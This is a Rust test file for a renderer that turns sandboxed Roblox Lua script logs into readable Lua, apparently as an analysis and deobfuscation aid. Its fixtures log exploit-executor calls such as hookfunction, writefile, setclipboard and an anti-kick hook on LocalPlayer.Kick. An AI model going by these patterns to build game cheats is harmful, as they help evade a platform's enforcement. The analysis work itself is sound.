    e.errored = Some("error".into());
    b.ev(1, 3, call(builtin("print"), None, vec![Value::Bool { v: false }, s("LocalScript:1: deep")], None));
    let out = render_ok(&b.log);
    let t = &out.text;
    let open = t.find("pcall(function()").unwrap_or_else(|| panic!("{t}"));
    let err = t.find("error(\"deep\")").unwrap();
    let close = t[open..].find("\nend)").map(|k| open + k).unwrap_or_else(|| panic!("{t}"));
    assert!(open < err && err < close, "{t}");
    assert!(t.find("print(false").unwrap() > close, "{t}");
}

/// Item 6: a handler the sandbox's simulated input ran is marked as such
/// inside its body and in the summary; one nobody fired says it never ran.
#[test]
fn simulated_handler_runs_are_marked_and_unfired_handlers_say_never_ran() {
    let mut b = B::new("sim.lua");
    let gui = inst("iref:btn", "TextButton", vec![seg("TextButton", SegVia::NilParent, "TextButton")]);
    let click = Value::Signal { owner: Box::new(gui.clone()), event: "MouseButton1Click".into() };
    let on_click = func(40, None, 3, &[]);
    b.ev(1, 3, call(method("RBXScriptSignal", "Connect"), Some(click.clone()), vec![on_click.clone()], Some(vec![Value::Conn { vid: 41 }])));
    b.ev(1, 3, EventKind::Connect { signal: click, how: ConnectHow::Connect, func: on_click.clone(), conn: Value::Conn { vid: 41 } });
    let bind = inst("iref:be", "BindableEvent", vec![seg("BindableEvent", SegVia::NilParent, "BindableEvent")]);
    let ev = Value::Signal { owner: Box::new(bind), event: "Event".into() };
    let never = func(42, None, 5, &[]);
    b.ev(1, 5, call(method("RBXScriptSignal", "Connect"), Some(ev.clone()), vec![never.clone()], Some(vec![Value::Conn { vid: 43 }])));
    b.ev(1, 5, EventKind::Connect { signal: ev, how: ConnectHow::Connect, func: never, conn: Value::Conn { vid: 43 } });
    // A third handler ran (simulated) but made no logged call.
    let enter = Value::Signal { owner: Box::new(gui.clone()), event: "MouseEnter".into() };
    let quiet = func(44, None, 7, &["x", "y"]);
    b.ev(1, 7, call(method("RBXScriptSignal", "Connect"), Some(enter.clone()), vec![quiet.clone()], Some(vec![Value::Conn { vid: 45 }])));
    b.ev(1, 7, EventKind::Connect { signal: enter, how: ConnectHow::Connect, func: quiet.clone(), conn: Value::Conn { vid: 45 } });
    b.thread(2, 1, SpawnHow::Callback, on_click);
    b.log.threads.last_mut().unwrap().simulated = Some("TextButton.MouseButton1Click()".into());
    b.ev(2, 4, call(exec("writefile"), None, vec![s("click.txt"), s("x")], None));
    b.thread(3, 1, SpawnHow::Callback, quiet);
    b.log.threads.last_mut().unwrap().simulated = Some("TextButton.MouseEnter(120, 80)".into());
    let out = render_ok(&b.log);
    let t = &out.text;
    let at_connect = t.find(":Connect(function()").expect("connect");
    let marker = t.find("-- simulated by the env logger, not the script: it fired TextButton.MouseButton1Click()").expect(t);
    let write = t.find("writefile(\"click.txt\"").expect(t);
    assert!(at_connect < marker && marker < write, "the simulated run shows inside its handler:\n{t}");
    assert!(t.contains("handler never ran"), "{t}");
    assert!(t.contains("the handler ran once, with no logged calls"), "{t}");
    assert!(!t.contains("no logged calls inside the handler"), "{t}");
    assert!(t.contains("Simulated input (sandbox, not the script)") && t.contains("2 handler runs"), "{t}");
}

/// Item 7: a hookfunction replacement's calls show inside the replacement,
/// on whatever thread the hooked function ran, one run per stretch; a hook
/// that never ran says so.
#[test]
fn hook_bodies_show_inside_the_hook_from_any_thread() {
    let mut b = B::new("hooks.lua");
    let print_fn = Value::Func { vid: 3, kind: FuncKind::Builtin, name: Some("print".into()), line: -1, params: vec![], vararg: true };
    let hook = Value::Func { vid: 4, kind: FuncKind::Script, name: None, line: 5, params: vec![], vararg: true };
    b.ev(1, 5, call(exec("hookfunction"), None, vec![print_fn.clone(), hook.clone()], Some(vec![print_fn.clone()])));
    // Run 1 on the root thread.
    b.ev(1, 9, call(builtin("print"), None, vec![s("a")], Some(vec![])));
    b.ev(1, 6, call(exec("writefile"), None, vec![s("hooked.txt"), s("a")], None)).caller.closure = Some(4);
    b.ev(1, 10, call(builtin("warn"), None, vec![s("between")], None));
    // Run 2 on a spawned thread.
    let body = func(20, None, 12, &[]);
    b.thread(2, 1, SpawnHow::TaskSpawn, body.clone());
    b.ev(1, 12, EventKind::Spawn { how: SpawnHow::TaskSpawn, child: 2, func: body, delay_s: None, args: vec![] });
    b.ev(2, 13, call(builtin("print"), None, vec![s("b")], Some(vec![])));
    b.ev(2, 6, call(exec("setclipboard"), None, vec![s("from thread 2")], None)).caller.closure = Some(4);
    // A hook nobody triggers.
    let warn_fn = Value::Func { vid: 5, kind: FuncKind::Builtin, name: Some("warn".into()), line: -1, params: vec![], vararg: true };
    b.ev(1, 20, call(exec("hookfunction"), None, vec![warn_fn.clone(), func(6, None, 20, &[])], Some(vec![warn_fn])));
    let out = render_ok(&b.log);
    let t = &out.text;
    let hook_line = t.find("hookfunction(print, function(").expect(t);
    let w = t.find("writefile(\"hooked.txt\"").expect(t);
    let c = t.find("setclipboard(\"from thread 2\")").expect(t);
    let between = t.find("warn(\"between\")").expect(t);
    assert!(hook_line < w && w < c && c < between, "both runs are in the hook body, before the later top-level calls:\n{t}");
    assert!(t.contains("-- run 2"), "{t}");
    assert!(t.contains("the hook never ran while logged"), "{t}");
}

/// Item 6 (merge review): OnInvoke runs on the invoker's thread, so there is
/// no thread to count; a later :Invoke of its object means it ran, never
/// "handler never ran".
#[test]
fn on_invoke_run_by_invoke_does_not_say_never_ran() {
    let mut b = B::new("invoke.lua");
    let bf = inst("iref:bf", "BindableFunction", vec![seg("BindableFunction", SegVia::NilParent, "BindableFunction")]);
    let sig = Value::Signal { owner: Box::new(bf.clone()), event: "OnInvoke".into() };
    let handler = func(50, None, 3, &["a", "b"]);
    b.ev(1, 3, EventKind::Connect { signal: sig, how: ConnectHow::Callback { member: "OnInvoke".into() }, func: handler, conn: Value::Conn { vid: 51 } });
    b.ev(1, 4, call(method("BindableFunction", "Invoke"), Some(bf.clone()), vec![n(2.0), n(3.0)], Some(vec![n(5.0)])));
    let other = inst("iref:bf2", "BindableFunction", vec![seg("BindableFunction", SegVia::NilParent, "BindableFunction")]);
    let sig2 = Value::Signal { owner: Box::new(other), event: "OnInvoke".into() };
    b.ev(1, 5, EventKind::Connect { signal: sig2, how: ConnectHow::Callback { member: "OnInvoke".into() }, func: func(52, None, 5, &[]), conn: Value::Conn { vid: 53 } });
    let out = render_ok(&b.log);
    let t = &out.text;
    let first = t.lines().find(|l| l.contains("-- L3")).expect(t);
    assert!(first.contains("the handler ran once, with no logged calls"), "{t}");
    let second = t.lines().find(|l| l.contains("-- L5")).expect(t);
    assert!(second.contains("handler never ran"), "{t}");
}

/// Item 11 (merge review): a signal read through one import
/// (`workspace.ChildAdded`, GETIMPORT) and connected is bound where it was
/// read, not written `(nil --[[ RBXScriptSignal userdata ]])`.
#[test]
fn an_imported_signal_that_is_connected_is_bound_where_read() {
    let mut b = B::new("import.lua");
    let sig = Value::Userdata { vid: 60, ty: "RBXScriptSignal".into() };
    b.ev(1, 2, EventKind::ImportRead { path: vec!["workspace".into(), "ChildAdded".into()], value: sig.clone() });
    b.ev(1, 2, EventKind::Connect { signal: sig, how: ConnectHow::Connect, func: func(61, None, 2, &["c"]), conn: Value::Conn { vid: 62 } });
    let out = render_ok(&b.log);
    let t = &out.text;
    assert!(t.contains("local childAdded = workspace.ChildAdded"), "{t}");
    assert!(t.contains("childAdded:Connect(function(c)"), "{t}");
    assert!(!t.contains("RBXScriptSignal userdata"), "{t}");
}

/// Item 8/11 (merge review): a C function read off an instance and handed
/// on (hookfunction(lp.Kick, ...)) is written as that member, never
/// `(nil --[[ C function Kick ]])`.
#[test]
fn a_c_method_read_off_an_instance_is_written_as_its_member() {
    let mut b = B::new("kick.lua");
    let lp = inst("iref:lp", "Player", vec![seg("Players", SegVia::Service, "Players"), seg("LocalPlayer", SegVia::Index, "Player")]);
    let kick = Value::Func { vid: 70, kind: FuncKind::C, name: Some("Kick".into()), line: -1, params: vec![], vararg: false };
    b.ev(1, 2, EventKind::Index { target: lp.clone(), key: "Kick".into(), value: kick.clone() });
    b.ev(1, 2, call(exec("hookfunction"), None, vec![kick, func(71, None, 2, &[])], None));
    let out = render_ok(&b.log);
    let t = &out.text;
    assert!(t.contains("hookfunction(LocalPlayer.Kick, ") || t.contains("hookfunction(game:GetService(\"Players\").LocalPlayer.Kick, "), "{t}");
    assert!(!t.contains("C function Kick ]])"), "{t}");
}

/// Item 10 (merge review): a function pcall'd three times is three runs of
/// it, never one body with its three errors in a row (the second and third
/// would be dead code after the first error when the log is replayed).
#[test]
fn a_function_pcalled_three_times_is_three_runs() {
    let mut b = B::new("pcall3.lua");
    let mid = func(20, Some("mid"), 2, &[]);
    for k in 0..3u32 {
        b.ev(1, 3 + k as i32, call(builtin("pcall"), None, vec![mid.clone()], Some(vec![Value::Bool { v: false }, s("LocalScript:1: deep")])));
        let e = b.ev(1, 1, call(builtin("error"), None, vec![s("deep")], None));
        e.caller.closure = Some(20);
        e.caller.within = Some(20);
        e.errored = Some("error".into());
        b.ev(1, 3 + k as i32, call(builtin("print"), None, vec![n(k as f64)], None));
    }
    let out = render_ok(&b.log);
    let t = &out.text;
    assert_eq!(t.matches("error(\"deep\")").count(), 1, "{t}");
    assert!(t.contains("(ran 2 more times with the same calls)"), "{t}");
}

/// Item 8 (merge review): datatype methods called through their function
/// value (an obfuscator's VM: Lerp(cf, cf2, 0.5)) read as method calls; a
/// constructor handed a datatype (Path2DControlPoint.new(udim2)) does not.
#[test]
fn datatype_methods_called_through_their_value_read_as_method_calls() {
    let mut b = B::new("dt.lua");
    let cf = Value::Dt { ty: "CFrame".into(), nums: vec![0.0, 0.0, 0.0, 1.0, 0.0, 0.0, 0.0, 1.0, 0.0, 0.0, 0.0, 1.0], text: None, parts: vec![] };
    let u = Value::Dt { ty: "UDim2".into(), nums: vec![0.5, 1.0, 0.5, 2.0], text: None, parts: vec![] };
    b.ev(1, 2, call(builtin("Lerp"), None, vec![cf.clone(), cf.clone(), n(0.5)], None));
    b.ev(1, 3, call(builtin("new"), None, vec![u], None));
    let out = render_ok(&b.log);
    let t = &out.text;
    assert!(t.contains(":Lerp(CFrame.new("), "{t}");
    assert!(!t.contains("C function Lerp"), "{t}");
    assert!(t.contains("C function new"), "{t}");
}

/// Item 2 (owner, 81/100): a function shown empty says whether it ran.
/// A pcall'd function ran (with nothing logged); a task.delay thread that
/// never ran says so; a spawned thread that ran with nothing logged says that.
#[test]
fn empty_functions_say_whether_they_ran() {
    let mut b = B::new("ran.lua");
    b.ev(1, 2, call(builtin("pcall"), None, vec![func(11, None, 2, &[])], Some(vec![Value::Bool { v: true }])));
    b.ev(1, 3, EventKind::Spawn { how: SpawnHow::TaskDelay, child: 2, func: func(12, None, 3, &[]), delay_s: Some(60.0), args: vec![] });
    b.thread(2, 1, SpawnHow::TaskDelay, func(12, None, 3, &[]));
    b.ev(1, 4, EventKind::Spawn { how: SpawnHow::TaskSpawn, child: 3, func: func(13, None, 4, &[]), delay_s: None, args: vec![] });
    b.thread(3, 1, SpawnHow::TaskSpawn, func(13, None, 4, &[]));
    b.log.threads.iter_mut().filter(|t| t.tid == 3).for_each(|t| t.ended = Some(ThreadResult::Returned { values: vec![] }));
    let t = render_ok(&b.log).text;
    let after = |k: &str| t.split(k).nth(1).map(|r| r.lines().take(2).collect::<Vec<_>>().join("\n")).unwrap_or_default();
    assert!(t.lines().find(|l| l.contains("pcall(")).is_some_and(|l| l.contains("the function ran, with no logged calls")), "{t}");
    assert!(after("task.delay(").contains("never ran"), "{t}");
    assert!(after("task.spawn(").contains("no logged calls") && !after("task.spawn(").contains("never ran"), "{t}");
}

fn block_lines(text: &str) -> Vec<super::collapse::Line> {
    text.lines().map(|l| super::collapse::Line { text: l.to_string(), seqs: vec![], starts: vec![], ends: vec![] }).collect()
}

fn joined(v: &[super::collapse::Line]) -> String {
    v.iter().map(|l| l.text.as_str()).collect::<Vec<_>>().join("\n")
}

#[test]
fn a_block_repeated_with_counting_numbers_folds_into_one_loop() {
    // pcall(function() error(i) end) for i = 2, 400, 2 (the obfuscated test's
    // loop): every turn's error inside its pcall, the values counting.
    let mut src = String::from("print(\"before\") -- L1\n");
    for i in (2..=400).step_by(2) {
        src.push_str(&format!(
            "pcall(function(...) -- L3 --> false, \"LocalScript:3: {i}\"; the obfuscator's note\n\tpcall(function(...) -- L3 waited {} ms\n\t\terror({i}) -- L3 !! errored: error\n\tend)\nend)\n",
            i % 7
        ));
    }
    src.push_str("print(\"after\") -- L9\n");
    let out = joined(&super::collapse::fold_blocks(block_lines(&src), 0));
    assert_eq!(out.lines().count(), 1 + 7 + 1, "{out}");
    assert!(out.contains("for i = 2, 400, 2 do -- x200"), "{out}");
    assert!(out.contains("\t\t\terror(i) -- L3 !! errored: error"), "{out}");
    assert!(out.contains("--> false, \"LocalScript:3: \" .. i;"), "{out}");
    assert!(out.starts_with("print(\"before\")") && out.ends_with("print(\"after\") -- L9"), "{out}");
    assert!(super::check::compile(&out).is_ok(), "{out}");
}

#[test]
fn blocks_that_differ_in_more_than_a_count_stay_as_they_are() {
    let src = "f(function() -- L1\n\tprint(1)\nend)\nf(function() -- L1\n\tprint(2)\nend)\nf(function() -- L1\n\twarn(3)\nend)\n";
    let out = joined(&super::collapse::fold_blocks(block_lines(src), 0));
    assert_eq!(out, src.trim_end());
    // Two turns are not a loop yet; three are.
    let two = "f(function() -- L1\n\tprint(1)\nend)\nf(function() -- L1\n\tprint(2)\nend)";
    assert_eq!(joined(&super::collapse::fold_blocks(block_lines(two), 0)), two);
}

/// Renders an exported log again (ENVLOG_JSON=path, writes path.lua and
/// path.raw.lua, the second without the compile fallback): for working on
/// the renderer against a real run.
#[test]
#[ignore]
fn render_exported_log() {
    let Ok(path) = std::env::var("ENVLOG_JSON") else { return };
    let text = std::fs::read_to_string(&path).unwrap();
    let log = crate::envlog::json_out::parse(&text).unwrap();
    let opts = LuaOptions::default();
    let out = render(&log, &opts);
    std::fs::write(format!("{path}.lua"), &out.text).unwrap();
    let an = analyze::analyze(&log, &opts.executor_names);
    let (raw, _, _) = render_pass(&log, &opts, &an, false, &Default::default(), &Default::default());
    std::fs::write(format!("{path}.raw.lua"), &raw.text).unwrap();
    if let Err((line, msg)) = check::compile(&raw.text) {
        std::fs::write(format!("{path}.err"), format!("{line:?}: {msg}")).unwrap();
    }
}
